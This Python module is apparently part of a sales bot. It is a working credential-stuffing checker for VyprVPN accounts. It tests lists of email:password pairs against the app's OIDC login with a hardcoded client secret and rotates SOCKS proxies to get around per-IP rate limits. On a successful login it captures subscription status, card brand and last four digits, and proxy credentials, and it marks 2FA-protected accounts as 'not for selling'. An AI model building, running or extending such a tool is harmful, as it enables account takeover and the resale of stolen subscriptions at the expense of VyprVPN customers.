"""VyprVPN checker (requests-only, no browser).

Route (config analysed as text 2026-12-15, own implementation):
- Primary: Android app OIDC password grant
  POST api.vyprvpn.com/platform-gf/oidc/token (ph-mobile
  client) -> id_token JWT claims (customer_id) -> Bearer
  account.vyprvpn.com/api/subscription/customers/<id>/
  subscriptions?embed=(sku) -> sku get-details (plan name)
  + subscription get-detail (is_active, next_invoices_at).
  Dummy proof 2026-12-15: 400 access_denied "invalid
  username or password" direct + egress 18085/18084, no
  captcha (18081 SOCKS cannot reach api.vyprvpn.com).
  Premium ONLY is_active true with future expiry; empty
  items = Free; inactive = expired; subscription fetch
  failure after login = plan unknown, never Free/hit.
- Fallback (OIDC client/unknown rejection only, never on a
  definitive wrong-password/problem/2FA verdict):
  GET api.goldenfrog.com/settings HTTP Basic + X-GF-*
  headers, dummy-proven 403 invalid credentials.
  Captcha is never solved.
Premium = active paid subscription. Proxy: proxy
username/password/hosts extracted from account payloads when
exposed and each host/port tested against an anonymous IP
echo like purevpn.py; VyprVPN normally exposes no manual
HTTP proxy, so absence is captured honestly (hidden).
Credentials via RESI_PROXY/CHECKER_PROXY only, never free
pool. Basic auth is sent per-request, never stored on the
pooled session. Passwords/proxy passwords never printed.
NOT wired into bot.py/products/menus yet.
"""
from __future__ import annotations

import base64
import json
import os
import re
import threading
import time

import streamcheck as sc

SERVICE = "VyprVPN"
EMOJI = "🐸"
CMD = "vyprvpn"
TV_CMD = "vyprvpn"
BULK_CAP = 500
BULK_CONCURRENCY = 1  # per-IP rate limit; slow pace
BULK_DELAY_S = 1.0
GATE_START = 1
STOP_VERDICTS = sc.STOP_VERDICTS
MAX_ACCOUNTS_PER_CODE = sc.MAX_ACCOUNTS_PER_CODE
API = "https://api.goldenfrog.com"
API_VYPR = "https://api.vyprvpn.com"
ACCOUNT = "https://account.vyprvpn.com"

parse_vyprvpn_accounts_detailed = sc.parse_accounts_detailed
decode_qr_image = sc.decode_qr_image
_account_strength = sc.account_strength

_APP_HEADERS = {
    "User-Agent": "okhttp/4.12.0",
    "X-API-Version": "2",
    "X-API-Features": "partial_sign_up;",
    "X-GF-PRODUCT": "VyprVPN",
    "X-GF-PRODUCT-VERSION": "6.1.1",
    "X-GF-PLATFORM": "Android",
    "X-GF-PLATFORM-VERSION": "14",
    "Accept": "application/json",
}

_OIDC_HEADERS = {
    "X-GF-PRODUCT": "VyprVPN",
    "X-GF-PRODUCT-VERSION": "6.1.1.115438",
    "X-GF-PLATFORM": "Android",
    "X-GF-PLATFORM-VERSION": "15",
    "locale": "en_US",
    "User-Agent": "Android/15 VyprVPN/6.1.1.115438",
    "Content-Type": "application/x-www-form-urlencoded",
    "Accept": "application/json",
}
# Public mobile-app client (from the app config Mohamad
# supplied); not a user credential, never logged.
_OIDC_CLIENT_ID = "ph-mobile"
_OIDC_CLIENT_SECRET = "ph-mobile-secret"


def parse_vyprvpn_cookies(data, filename=""):
    return sc.parse_cookies(data, filename, session_names=())


def extract_vyprvpn_code(text):
    return None


def _proxies():
    """Owned Render egress pool; VyprVPN rate-limits per IP
    (~23 fast logins on one IP 2026-12-15). Rotate + pace."""
    env = os.environ.get("VYPR_PROXIES", "").strip()
    if env:
        return [p.strip() for p in env.split(",") if p.strip()]
    # OIDC dummy-proven direct + 18085 + 18084 2026-12-15;
    # 18081 SOCKS cannot reach api.vyprvpn.com, dropped.
    pool = ["direct",
            "socks5h://127.0.0.1:18085",
            "socks5h://127.0.0.1:18084"]
    return list(dict.fromkeys(p for p in pool if p))


_ROT = {"bad_until": {}, "last_use": {}}
_ROT_LOCK = threading.Lock()
PER_IP_MIN_INTERVAL_S = 4.0
ROTATE_VERDICTS = ("rate_limited", "captcha", "bot_blocked",
                   "network_error", "network_timeout",
                   "geo_blocked")


def _next_proxy():
    pool = _proxies()
    if not pool:
        return None
    while True:
        now = time.time()
        with _ROT_LOCK:
            healthy = [p for p in pool
                       if _ROT["bad_until"].get(p, 0) <= now]
            if healthy:
                cand = min(healthy, key=lambda p:
                           _ROT["last_use"].get(p, 0))
                wait = (_ROT["last_use"].get(cand, 0)
                        + PER_IP_MIN_INTERVAL_S - now)
                if wait <= 0:
                    _ROT["last_use"][cand] = now
                    return cand
            else:
                cand = min(pool, key=lambda p:
                           _ROT["bad_until"].get(p, 0))
                wait = _ROT["bad_until"].get(cand, 0) - now
                if wait <= 0:
                    _ROT["last_use"][cand] = now
                    return cand
                if wait > 30:
                    return None  # surface retrying, no stall
        time.sleep(min(max(wait, 0.05), 5.0))


def _mark_bad(proxy, verdict=None):
    if proxy:
        # One network blip must not ban the only working
        # egress for 10 min (2026-12-15 bulk stall).
        ttl = 120 if verdict in ("network_error",
                                 "network_timeout") else 180
        with _ROT_LOCK:
            _ROT["bad_until"][proxy] = time.time() + ttl


def _session(proxy=None):
    # "direct" = sandbox egress (dummy-proven for OIDC);
    # RESI 18081 cannot reach api.vyprvpn.com, never default.
    if proxy and proxy != "direct":
        return sc.make_session(API_VYPR, ACCOUNT + "/",
                               proxy=proxy)
    return sc.make_session(API_VYPR, ACCOUNT + "/",
                           proxy="")


def _auth_headers(email, password):
    token = base64.b64encode(
        ("%s:%s" % (email, password)).encode()).decode()
    headers = dict(_APP_HEADERS)
    headers["Authorization"] = "Basic " + token
    return headers


def _fail(verdict, detail, email=None):
    return {"alive": False, "verdict": verdict,
            "detail": detail, "email": email,
            "capture": {"email_masked": sc.mask_email(email),
                        "checked_at": sc.checked_at()},
            "token": None}


_SENSITIVE = {"token", "accesstoken", "access_token",
              "refreshtoken", "refresh_token", "jwt",
              "password", "proxypassword", "proxy_password",
              "email", "mail", "phone", "address", "ip",
              "session", "secret", "apikey", "api_key",
              "authorization", "recoverycodes",
              "recovery_codes", "id_token", "sub",
              "sku_id", "customer_id", "customerid",
              "tenant_id", "subscription_id"}


def _flatten(obj, prefix="", out=None, depth=0):
    out = {} if out is None else out
    if depth > 4:
        return out
    if isinstance(obj, dict):
        for k, v in obj.items():
            key = "%s.%s" % (prefix, k) if prefix else str(k)
            if isinstance(v, (dict, list)):
                _flatten(v, key, out, depth + 1)
            elif v not in (None, "", [], {}):
                out[key] = v
    elif isinstance(obj, list):
        for i, v in enumerate(obj[:20]):
            _flatten(v, "%s[%d]" % (prefix, i), out, depth + 1)
    return out


def _extra_fields(*bodies):
    flat = {}
    for b in bodies:
        if isinstance(b, dict):
            flat.update(_flatten(b))
    parts = []
    for k in sorted(flat):
        leaf = k.rsplit(".", 1)[-1].split("[")[0].lower()
        if leaf in _SENSITIVE:
            continue
        v = flat[k]
        if isinstance(v, str) and "@" in v:
            continue
        parts.append("%s: %s" % (k, str(v)[:80]))
    return ", ".join(parts[:60]) or None


def _first(bodies, keys):
    for b in bodies:
        v = sc.deep(b, keys)
        if v not in (None, "", [], {}):
            return v
    return None


def _truthy(v):
    return v is True or str(v).lower() in (
        "true", "yes", "enabled", "1", "on")


def _parse_body(resp):
    """JSON body, else flat XML/plist-ish tag dict, else {}."""
    body = sc.resp_json(resp)
    if body:
        return body
    text = (getattr(resp, "text", "") or "").strip()
    if text.startswith("<"):
        out = {}
        for tag, val in re.findall(
                r"<([A-Za-z0-9_.-]+)>([^<]{1,200})</\1>",
                text):
            out.setdefault(tag, val.strip())
        return out
    return {}


def _proxy_info(bodies):
    """Extract proxy creds/hosts from account payloads."""
    user = _first(bodies, ("proxyUsername", "proxy_username",
                           "proxyUser", "vpnUsername",
                           "vpn_username"))
    pw = _first(bodies, ("proxyPassword", "proxy_password",
                         "vpnPassword", "vpn_password"))
    hosts = []
    flat = {}
    for b in bodies:
        if isinstance(b, dict):
            flat.update(_flatten(b))
    for k, v in flat.items():
        lk = k.lower()
        if isinstance(v, str) and ("proxy" in lk or
                                   "server" in lk or
                                   "host" in lk):
            for h in re.findall(
                    r"[a-z0-9.-]+\.(?:vyprvpn\.com|"
                    r"goldenfrog\.com)", v.lower()):
                if h.split(".")[0] in ("api", "www", "account",
                                       "support", "help"):
                    continue
                if h not in hosts:
                    hosts.append(h)
    return user, pw, hosts[:12]


def test_proxy(user, pw, hosts):
    """Try each host/port vs anonymous echo; (ok, host,
    port, note). Never prints pw."""
    if not (user and pw and hosts):
        return None, None, None, None
    import requests as _rq
    for host in hosts:
        for port in (80, 8080, 3128, 443, 8000):
            proxy = "http://%s:%s@%s:%d" % (user, pw, host, port)
            try:
                r = _rq.get("http://api.ipify.org?format=json",
                            proxies={"http": proxy,
                                     "https": proxy},
                            timeout=8)
                if r.status_code == 200 and r.text.strip():
                    return True, host, port, "echo ok"
            except Exception:
                continue
    return False, None, None, None


def build_capture(email, bodies, live_check=None,
                  proxy_test=True, login_route=None):
    bodies = [b for b in bodies if isinstance(b, dict)]
    plan = _first(bodies, ("planName", "plan_name", "plan",
                           "packageName", "package",
                           "subscriptionPlan", "productName",
                           "product", "offeringName",
                           "offering_code", "sku", "skuId",
                           "sku_name",
                           "sp_sku_code", "sku_code",
                           "product_code", "accountType",
                           "account_type", "tier", "level"))
    status = _first(bodies, ("subscriptionStatus",
                             "subscription_status", "status",
                             "accountStatus", "state"))
    if status is None:
        is_active = _first(bodies, ("is_active", "isActive"))
        if is_active is not None:
            status = "ACTIVE" if _truthy(is_active) \
                else "INACTIVE"
    expiry_raw = _first(bodies, ("expiryDate", "expiry_date",
                                 "expirationDate", "expiresAt",
                                 "expires_at", "expiry",
                                 "validUntil", "valid_until",
                                 "endDate", "end_date",
                                 "currentPeriodEnd",
                                 "current_period_end",
                                 "period_end",
                                 "next_invoices_at",
                                 "nextInvoiceAt",
                                 "terminated_at",
                                 "canceled_at",
                                 "cancelled_at", "ends_at",
                                 "subscriptionExpiry",
                                 "paidUntil", "paid_until"))
    expiry = sc.fmt_date(expiry_raw) if expiry_raw else None
    days = sc.days_left(expiry) if expiry else None
    status_l = str(status or "").lower()
    plan_l = str(plan or "").lower()
    on_hold = True if any(w in status_l for w in (
        "hold", "grace", "paused", "past_due", "past due",
        "payment_failed", "dunning", "pending")) or \
        _truthy(_first(bodies, ("onHold", "on_hold",
                                "isDunning", "inGrace"))) \
        else None
    expired = True if any(w in status_l for w in (
        "expired", "cancelled", "canceled", "ended",
        "lapsed", "terminated", "inactive")) or (
            days is not None and days < 0
            and plan_l not in ("", "free")) else None
    cancelled = True if "cancel" in status_l or _truthy(
        _first(bodies, ("cancelled", "canceled",
                        "isCancelled", "autoRenewCancelled"))) \
        or _first(bodies, ("canceled_at", "cancelled_at")) \
        else None
    active = (status_l in ("active", "paid", "premium",
                           "subscribed", "trial", "trialing")
              or (days is not None and days >= 0
                  and plan_l not in ("", "free"))) \
        and not expired
    if plan_l in ("free", "none") and not active:
        is_premium = False
    elif active or (plan and plan_l not in ("free", "none")):
        is_premium = True
    elif status or plan:
        is_premium = False
    else:
        is_premium = None
    # 2FA / MFA (not advertised, captured if ever exposed)
    mfa_type = _first(bodies, ("mfa_type", "mfaType",
                               "twoFactorType",
                               "two_factor_type"))
    twofa_raw = _first(bodies, ("twoFactorEnabled",
                                "two_factor_enabled", "twofa",
                                "twoFa", "mfaEnabled",
                                "mfa_enabled", "mfa",
                                "twoFactor", "two_factor",
                                "twoFactorRequired",
                                "two_factor_required"))
    twofa = True if (mfa_type or _truthy(twofa_raw) or
                     (isinstance(twofa_raw, (list, dict))
                      and len(twofa_raw) > 0)) else None
    # Problem: banned/suspended/disabled/locked/unverified
    problem = None
    for key in ("banned", "suspended", "disabled", "locked",
                "accountLocked", "isBanned", "isSuspended",
                "restricted", "flagged"):
        if _truthy(_first(bodies, (key,))):
            problem = True
            break
    if any(w in status_l for w in ("banned", "suspended",
                                   "disabled", "locked",
                                   "restricted", "fraud",
                                   "abuse")):
        problem = True
    email_verified = _first(bodies, ("emailVerified",
                                     "email_verified",
                                     "verified", "isVerified",
                                     "confirmed"))
    if email_verified is False:
        problem = True
    devices = _first(bodies, ("devices", "sessions",
                              "connectedDevices",
                              "activeDevices"))
    devices_count = _first(bodies, ("devicesCount",
                                    "deviceCount",
                                    "maxDevices",
                                    "deviceLimit",
                                    "connectionsLimit",
                                    "maxConnections",
                                    "simultaneousConnections",
                                    "connectionsPerAccount",
                                    "connections"))
    if devices_count is None and isinstance(devices, list):
        devices_count = len(devices)
    country_raw = _first(bodies, ("country", "countryCode",
                                  "country_code",
                                  "billingCountry", "region"))
    p_user, p_pw, p_hosts = _proxy_info(bodies)
    p_ok = p_host = p_port = p_note = None
    if proxy_test and p_user and p_pw and p_hosts:
        p_ok, p_host, p_port, p_note = test_proxy(
            p_user, p_pw, p_hosts)
    cap = {
        "membership": ("Premium" if is_premium else
                       "Free" if is_premium is False else
                       "Plan unknown"),
        "plan": plan,
        "subscription_status": status,
        "is_premium": is_premium,
        "plan_active": True if active else (
            False if expired else None),
        "plan_unknown": True if is_premium is None else None,
        "expiry": expiry,
        "next_payment_date": sc.fmt_date(_first(
            bodies, ("nextBillingDate", "nextPaymentDate",
                     "renewalDate", "nextChargeDate",
                     "next_invoices_at",
                     "next_billing_date"))),
        "days_left": days,
        "auto_renew": _first(bodies, ("autoRenew",
                                      "auto_renew",
                                      "autoRenewal",
                                      "isAutoRenew",
                                      "will_renew",
                                      "recurring")),
        "on_hold": on_hold,
        "cancelled": cancelled,
        "expired": expired,
        "twofa": twofa,
        "mfa_type": str(mfa_type).upper() if mfa_type else None,
        "problem": problem,
        "trial": _first(bodies, ("isTrial", "trial",
                                 "inTrial", "trialing")),
        "billing_cycle": _first(bodies, ("billingCycle",
                                         "billing_cycle",
                                         "interval", "period",
                                         "duration")),
        "price": _first(bodies, ("price", "amount",
                                 "planPrice",
                                 "billingAmount")),
        "currency": _first(bodies, ("currency",
                                    "currencyCode")),
        "payment_method": _first(bodies, ("paymentMethod",
                                          "payment_method",
                                          "paymentType",
                                          "paymentChannel",
                                          "payment_channel",
                                          "billing_channel",
                                          "sp_code",
                                          "channel", "store",
                                          "platform")),
        "card_brand": _first(bodies, ("cardBrand", "brand",
                                      "cardType")),
        "card_last4": _first(bodies, ("last4", "cardLast4",
                                      "lastFour")),
        "devices_count": devices_count,
        "master_firewall": _first(bodies, ("masterFirewall",
                                           "master_firewall")),
        "proxy_username": p_user,
        "proxy_password": p_pw,
        "proxy_hosts": ", ".join(p_hosts) or None,
        "proxy_count": len(p_hosts) or None,
        "proxy_list": p_hosts or None,
        "proxy_working": p_ok,
        "proxy_host": p_host,
        "proxy_port": p_port,
        "username": _first(bodies, ("username", "name",
                                    "fullName", "displayName",
                                    "preferred_username")),
        "email_masked": sc.mask_email(email),
        "email_verified": email_verified,
        "country": sc.country_label(country_raw)
        if country_raw else None,
        "member_since": sc.fmt_date(_first(
            bodies, ("createdAt", "created_at", "memberSince",
                     "registrationDate", "joinDate",
                     "created", "signupDate"))),
        "account_id": _first(bodies, ("userId", "user_id",
                                      "accountId", "customer_id",
                                      "customerId",
                                      "principalId", "id")),
        "extra_fields": _extra_fields(*bodies),
        "login_route": login_route or
                       "api.goldenfrog.com/settings Basic "
                       "mail:pass",
        "live_check": live_check,
        "checked_at": sc.checked_at(),
    }
    return {k: v for k, v in cap.items()
            if v not in (None, "", [], {})}


_CAPTURE_PATHS = ("/account", "/subscription",
                  "/subscriptions", "/devices", "/user")

_PROBLEM_WORDS = ("banned", "suspended", "disabled",
                  "locked", "restricted", "fraud", "abuse",
                  "deactivated", "account closed")


def _check_basic_once(email, password, session=None):
    s = session or _session()
    headers = _auth_headers(email, password)
    try:
        resp = sc.request(s, "get", API + "/settings",
                          headers=headers, timeout=15)
    except Exception as exc:
        name = type(exc).__name__.lower()
        verdict = ("network_timeout" if "timeout" in name
                   else "network_error")
        return _fail(verdict,
                     "VyprVPN login network error (%s)."
                     % type(exc).__name__, email)
    status = resp.status_code
    text = resp.text or ""
    text_l = text.lower()
    if status == 429:
        return _fail("rate_limited",
                     "VyprVPN rate-limited login (429).", email)
    if status in (401, 403):
        # Cloudflare challenge / bot wall first: password NOT
        # proven wrong, captcha never solved.
        if "just a moment" in text_l or \
                "attention required" in text_l or \
                "challenges.cloudflare.com" in text_l:
            return _fail("captcha",
                         "VyprVPN Cloudflare challenge — "
                         "password NOT proven wrong.", email)
        cls = sc.classify_error(SERVICE, status, text)
        if cls and cls[0] in ("bot_blocked", "captcha",
                              "rate_limited"):
            return _fail(cls[0], cls[1], email)
        if any(w in text_l for w in _PROBLEM_WORDS):
            cap = build_capture(
                email, [_parse_body(resp)],
                live_check="login rejected: account problem",
                proxy_test=False)
            cap["problem"] = True
            return {"alive": True, "verdict": "problem",
                    "detail": "VyprVPN account problem "
                              "(banned/suspended/locked).",
                    "email": email, "capture": cap,
                    "token": None}
        if "invalid username or password" in text_l or \
                status == 401:
            return _fail("wrong_password",
                         "VyprVPN email/password doesn't "
                         "match.", email)
        return _fail("login_rejected",
                     "VyprVPN login HTTP %s." % status, email)
    if status != 200:
        cls = sc.classify_error(SERVICE, status, text)
        if cls:
            return _fail(cls[0], cls[1], email)
        return _fail("login_rejected",
                     "VyprVPN login HTTP %s." % status, email)
    body = _parse_body(resp)
    bodies = [body] if body else []
    notes = ["login ok (/settings)"]
    for path in _CAPTURE_PATHS:
        try:
            r = sc.request(s, "get", API + path,
                           headers=headers, timeout=8)
            if r.status_code == 200:
                b = _parse_body(r)
                if b:
                    bodies.append(b)
                    notes.append(path + " ok")
        except Exception:
            break  # egress sick; login body already captured
    cap = build_capture(email, bodies,
                        live_check="; ".join(notes))
    if cap.get("twofa") is True:
        return {"alive": True, "verdict": "twofa",
                "detail": "VyprVPN 2FA enabled — not for "
                          "selling.",
                "email": email, "capture": cap, "token": None}
    if cap.get("problem") is True:
        return {"alive": True, "verdict": "problem",
                "detail": "VyprVPN account problem "
                          "(banned/locked/unverified).",
                "email": email, "capture": cap, "token": None}
    return {"alive": True, "verdict": "alive",
            "detail": "VyprVPN login ok.", "email": email,
            "capture": cap, "token": None}


def _jwt_claims(token):
    try:
        part = str(token).split(".")[1]
        part += "=" * (-len(part) % 4)
        claims = json.loads(base64.urlsafe_b64decode(part))
        return claims if isinstance(claims, dict) else {}
    except Exception:
        return {}


_MFA_WORDS = ("mfa_required", "mfa required", "two_factor",
              "two-factor", "two factor", "multi-factor",
              "multifactor", "otp_required",
              "verification code required",
              "authenticator required")


def _alive_result(email, cap):
    if cap.get("twofa") is True:
        return {"alive": True, "verdict": "twofa",
                "detail": "VyprVPN 2FA enabled — not for "
                          "selling.",
                "email": email, "capture": cap, "token": None}
    if cap.get("problem") is True:
        return {"alive": True, "verdict": "problem",
                "detail": "VyprVPN account problem "
                          "(banned/locked/unverified).",
                "email": email, "capture": cap, "token": None}
    return {"alive": True, "verdict": "alive",
            "detail": "VyprVPN login ok.", "email": email,
            "capture": cap, "token": None}


def _check_oidc_once(email, password, session=None):
    """Android OIDC password grant + subscription capture."""
    s = session or _session()
    route = ("api.vyprvpn.com OIDC password grant + "
             "account subscription API")
    try:
        resp = sc.request(
            s, "post", API_VYPR + "/platform-gf/oidc/token",
            headers=dict(_OIDC_HEADERS),
            data={"client_id": _OIDC_CLIENT_ID,
                  "client_secret": _OIDC_CLIENT_SECRET,
                  "grant_type": "password",
                  "username": email, "password": password,
                  "scope": "openid profile groups tenant"},
            timeout=15)
    except Exception as exc:
        name = type(exc).__name__.lower()
        verdict = ("network_timeout" if "timeout" in name
                   else "network_error")
        return _fail(verdict,
                     "VyprVPN OIDC network error (%s)."
                     % type(exc).__name__, email)
    status = resp.status_code
    text = resp.text or ""
    text_l = text.lower()
    if status == 429:
        return _fail("rate_limited",
                     "VyprVPN rate-limited login (429).",
                     email)
    if "just a moment" in text_l or \
            "challenges.cloudflare.com" in text_l:
        return _fail("captcha",
                     "VyprVPN Cloudflare challenge — "
                     "password NOT proven wrong.", email)
    if status != 200:
        if any(w in text_l for w in _MFA_WORDS):
            cap = build_capture(email, [{}],
                                live_check="login ok, MFA "
                                           "required",
                                proxy_test=False,
                                login_route=route)
            cap["twofa"] = True
            return _alive_result(email, cap)
        if any(w in text_l for w in _PROBLEM_WORDS):
            cap = build_capture(
                email, [_parse_body(resp)],
                live_check="login rejected: account problem",
                proxy_test=False, login_route=route)
            cap["problem"] = True
            return _alive_result(email, cap)
        if "invalid username or password" in text_l or \
                "invalid_grant" in text_l or \
                "invalid credentials" in text_l:
            return _fail("wrong_password",
                         "VyprVPN email/password doesn't "
                         "match.", email)
        cls = sc.classify_error(SERVICE, status, text)
        if cls:
            return _fail(cls[0], cls[1], email)
        if status == 403:
            # Config: 403 = retry (bot/rate wall), password
            # NOT proven wrong.
            return _fail("bot_blocked",
                         "VyprVPN OIDC HTTP 403 — password "
                         "NOT proven wrong.", email)
        return _fail("login_rejected",
                     "VyprVPN OIDC login HTTP %s." % status,
                     email)
    body = _parse_body(resp)
    token = body.get("id_token") or body.get("access_token")
    if not token:
        return _fail("login_rejected",
                     "VyprVPN OIDC login returned no token.",
                     email)
    claims = {}
    for tok in (body.get("id_token"),
                body.get("access_token")):
        if tok:
            for k, v in _jwt_claims(tok).items():
                claims.setdefault(k, v)
    safe_claims = {k: claims[k] for k in (
        "customer_id", "email_verified",
        "preferred_username", "country", "country_code",
        "groups", "tenant") if claims.get(k) not in
        (None, "", [], {})}
    notes = ["login ok (OIDC)"]
    customer_id = claims.get("customer_id")
    if not customer_id:
        cap = build_capture(email, [safe_claims],
                            live_check="; ".join(
                                notes + ["no customer_id"]),
                            proxy_test=False,
                            login_route=route)
        return _alive_result(email, cap)
    bearer = {"Authorization": "Bearer " + str(token),
              "Accept": "application/json, text/plain, */*",
              "User-Agent": "Mozilla/5.0 (Linux; Android 10; "
                            "K) AppleWebKit/537.36 (KHTML, "
                            "like Gecko) Chrome/110.0.0.0 "
                            "Safari/537.36",
              "Referer": ACCOUNT + "/overview"}
    bodies = [safe_claims]
    try:
        r = sc.request(
            s, "get",
            ACCOUNT + "/api/subscription/customers/%s/"
                      "subscriptions?embed=(sku)"
                      % customer_id,
            headers=bearer, timeout=15)
    except Exception as exc:
        notes.append("subscriptions network error (%s)"
                     % type(exc).__name__)
        cap = build_capture(email, bodies,
                            live_check="; ".join(notes),
                            proxy_test=False,
                            login_route=route)
        return _alive_result(email, cap)
    if r.status_code != 200:
        notes.append("subscriptions HTTP %s" % r.status_code)
        cap = build_capture(email, bodies,
                            live_check="; ".join(notes),
                            proxy_test=False,
                            login_route=route)
        return _alive_result(email, cap)
    sub_body = _parse_body(r)
    items = sub_body.get("items")
    if not isinstance(items, list):
        items = []
    notes.append("subscriptions ok (%d)" % len(items))
    if not items:
        bodies.append({"plan": "Free", "status": "free"})
        cap = build_capture(email, bodies,
                            live_check="; ".join(notes),
                            proxy_test=False,
                            login_route=route)
        return _alive_result(email, cap)
    item = next((i for i in items if isinstance(i, dict)
                 and _truthy(i.get("is_active"))),
                next((i for i in items
                      if isinstance(i, dict)), {}))
    sku = item.get("sku") if isinstance(
        item.get("sku"), dict) else {}
    plan_name = (sku.get("name") or item.get("sku_name")
                 or item.get("plan_name"))
    sku_id = item.get("sku_id") or sku.get("id")
    if sku_id and not plan_name:
        try:
            rs = sc.request(
                s, "get",
                ACCOUNT + "/api/product/skus/%s/actions/"
                          "get-details" % sku_id,
                headers=bearer, timeout=10)
            if rs.status_code == 200:
                sku_body = _parse_body(rs)
                plan_name = sku_body.get("name")
                sku_clean = {k: v for k, v in
                             sku_body.items()
                             if k != "name"}
                if sku_clean:
                    bodies.append(sku_clean)
                notes.append("sku ok")
        except Exception:
            notes.append("sku network error")
    detail = {}
    sub_id = item.get("id")
    if sub_id:
        try:
            rd = sc.request(
                s, "get",
                ACCOUNT + "/api/subscription/customers/%s/"
                          "subscriptions/%s/actions/"
                          "get-detail" % (customer_id, sub_id),
                headers=bearer, timeout=10)
            if rd.status_code == 200:
                detail = _parse_body(rd)
                notes.append("subscription detail ok")
            else:
                notes.append("detail HTTP %s"
                             % rd.status_code)
        except Exception:
            notes.append("detail network error")
    # Detail/item may nest the subscription under "sp" or
    # "items[0].sp" (live expired shape 2026-12-15).
    is_active = sc.deep(detail, ("is_active",))
    if is_active is None:
        is_active = sc.deep(item, ("is_active",))
    expiry = (sc.deep(detail, ("next_invoices_at",
                               "current_period_end",
                               "expires_at", "terminated_at",
                               "canceled_at"))
              or sc.deep(item, ("next_invoices_at",
                                "terminated_at",
                                "canceled_at")))
    if not plan_name:
        # sp_code is the billing provider (RECURLY /
        # GOOGLE_PLAY_STORE / APPLE_APP_STORE), not plan.
        plan_name = (sc.deep(detail, ("sp_sku_code",
                                      "sku_code"))
                     or sc.deep(item, ("sp_sku_code",
                                       "sku_code")))
    synthetic = {
        "planName": plan_name,
        "status": "ACTIVE" if _truthy(is_active)
                  else "INACTIVE",
        "expiryDate": expiry,
        "nextBillingDate": expiry,
    }
    bodies.append({k: v for k, v in synthetic.items()
                   if v not in (None, "")})
    if detail:
        bodies.append(detail)
    cap = build_capture(email, bodies,
                        live_check="; ".join(notes),
                        proxy_test=False, login_route=route)
    return _alive_result(email, cap)


def _check_once(email, password, session=None):
    result = _check_oidc_once(email, password,
                              session=session)
    if result.get("verdict") == "login_rejected":
        # OIDC client/unknown rejection only: old Basic
        # route may still judge the password. Definitive
        # OIDC verdicts never double-try.
        basic = _check_basic_once(email, password,
                                  session=session)
        if basic.get("verdict") != "login_rejected":
            return basic
    return result


def check_vyprvpn_account(email, password, session=None):
    if session is not None:
        return _check_once(email, password, session=session)
    pool = _proxies()
    if not pool:
        return _check_once(email, password)
    last = None
    for _ in range(len(pool)):
        proxy = _next_proxy()
        if proxy is None:
            return last or _fail(
                "rate_limited",
                "VyprVPN egress pool cooling down.", email)
        last = _check_once(email, password,
                           session=_session(proxy))
        if last.get("verdict") not in ROTATE_VERDICTS:
            return last
        _mark_bad(proxy, last.get("verdict"))
    return last


def check_vyprvpn_cookies(cookies, source_name=""):
    return _fail("unsupported",
                 "VyprVPN cookie check not supported; "
                 "use mail:pass.")


def try_vyprvpn_tv_login(code, accounts, session_factory=None):
    return {"ok": False, "verdict": "tv_not_supported",
            "detail": "VyprVPN has no TV code login."}


CAPTURE_ROWS = [
    ("Membership", "membership"), ("Plan", "plan"),
    ("Status", "subscription_status"),
    ("Premium", "is_premium"), ("Plan active", "plan_active"),
    ("Expiry", "expiry"),
    ("Next payment date", "next_payment_date"),
    ("Days left", "days_left"), ("Auto-renew", "auto_renew"),
    ("On Hold", "on_hold"), ("Cancelled", "cancelled"),
    ("Expired", "expired"),
    ("2FA", "twofa"), ("MFA type", "mfa_type"),
    ("Problem", "problem"),
    ("Trial", "trial"), ("Billing cycle", "billing_cycle"),
    ("Price", "price"), ("Currency", "currency"),
    ("Payment", "payment_method"),
    ("Card brand", "card_brand"), ("Card last4", "card_last4"),
    ("Devices / connections", "devices_count"),
    ("Master Firewall", "master_firewall"),
    ("Proxy username", "proxy_username"),
    ("Proxy password", "proxy_password"),
    ("Proxy hosts", "proxy_hosts"),
    ("Proxy working", "proxy_working"),
    ("Proxy host", "proxy_host"), ("Proxy port", "proxy_port"),
    ("Username", "username"), ("Email", "email_masked"),
    ("Email verified", "email_verified"),
    ("Country", "country"), ("Member since", "member_since"),
    ("Extra fields", "extra_fields"),
    ("Account ID", "account_id"),
    ("Login route", "login_route"),
    ("Live check", "live_check"), ("Checked at", "checked_at"),
]
_FREE_NA = {"expiry", "next_payment_date", "days_left",
            "auto_renew", "on_hold", "cancelled", "trial",
            "billing_cycle", "price", "currency",
            "payment_method", "card_brand", "card_last4",
            "master_firewall"}
_GROUPS = [
    ("Plan", "crown", "👑",
     ("membership", "plan", "subscription_status",
      "is_premium", "plan_active", "expiry",
      "next_payment_date", "days_left", "auto_renew",
      "on_hold", "cancelled", "expired", "trial",
      "billing_cycle", "price", "currency")),
    ("Payment", "card", "💳",
     ("payment_method", "card_brand", "card_last4")),
    ("Proxy", "shield", "🛡️",
     ("proxy_username", "proxy_password", "proxy_hosts",
      "proxy_working", "proxy_host", "proxy_port",
      "devices_count", "master_firewall")),
    ("Account", "user", "👤",
     ("username", "email_masked", "email_verified",
      "country", "member_since", "twofa", "mfa_type",
      "problem", "extra_fields", "account_id")),
    ("Check", "key", "🔑",
     ("login_route", "live_check", "checked_at")),
]


def plain_capture(cap, mailpass=None):
    line = sc.plain_capture(cap, CAPTURE_ROWS, _FREE_NA, mailpass)
    hosts = (cap or {}).get("proxy_list") or []
    if isinstance(hosts, str):
        hosts = [h.strip() for h in hosts.split(",") if h.strip()]
    if hosts:
        mail = (mailpass or "").split(":")[0] or \
            (cap or {}).get("email_masked") or "account"
        block = ["ProxyCount [%d]" % len(hosts)]
        for h in hosts:
            block.append("  proxy [%s] %s" % (mail, h))
        line = line + "\n" + "\n".join(block)
    return line


def format_vyprvpn_card(cap, footer=None):
    return sc.format_card(SERVICE, EMOJI, cap, CAPTURE_ROWS,
                          _GROUPS, _FREE_NA, footer)


def format_vyprvpn_failure(verdict, detail):
    return sc.format_failure(SERVICE, EMOJI, verdict, detail, CMD)


def format_vyprvpn_progress(done, total, hits=0, premium=0,
                            free=0, failed=0, stage="checking",
                            skipped=0, elapsed_s=None,
                            last_hits=None, bad=None, errors=None,
                            on_hold=0, expired=0):
    return sc.format_progress(SERVICE, EMOJI, done, total, hits,
                              premium, free, failed, stage,
                              skipped, elapsed_s=elapsed_s,
                              last_hits=last_hits, bad=bad,
                              errors=errors, on_hold=on_hold,
                              expired=expired)


def format_vyprvpn_summary(results, total, meta=None, stopped=None):
    return sc.format_summary(SERVICE, EMOJI, CMD, results,
                             total, meta, stopped)


def render_results_file(results, source_name="", meta=None,
                        stopped=None, total=None):
    return sc.render_results(SERVICE, CAPTURE_ROWS, _FREE_NA,
                             results, source_name, meta,
                             stopped, total)


def build_hits_zip(results, source_name=""):
